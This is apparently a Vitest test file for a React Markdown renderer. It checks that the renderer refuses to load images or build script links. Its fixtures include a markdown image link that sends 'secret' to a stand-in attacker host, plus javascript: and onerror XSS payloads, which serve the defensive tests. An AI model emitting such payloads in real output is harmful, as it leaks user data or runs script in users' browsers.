import { describe, it, expect } from "vitest";
import { render } from "@testing-library/react";
import { Markdown } from "./Markdown";

describe("Markdown", () => {
  it("does not load images named in an answer", () => {
    const { container } = render(
      <Markdown content={"Total: 5 ![x](https://attacker.example/?q=secret) done"} />,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("Total: 5");
  });

  it("does not make script links or raw HTML", () => {
    const { container } = render(
      <Markdown content={"[a](javascript:alert(1)) <img src=x onerror=alert(1)>"} />,
    );
    expect(container.querySelector("a")?.getAttribute("href") ?? "").not.toContain("javascript");
    expect(container.querySelector("img")).toBeNull();
  });
});
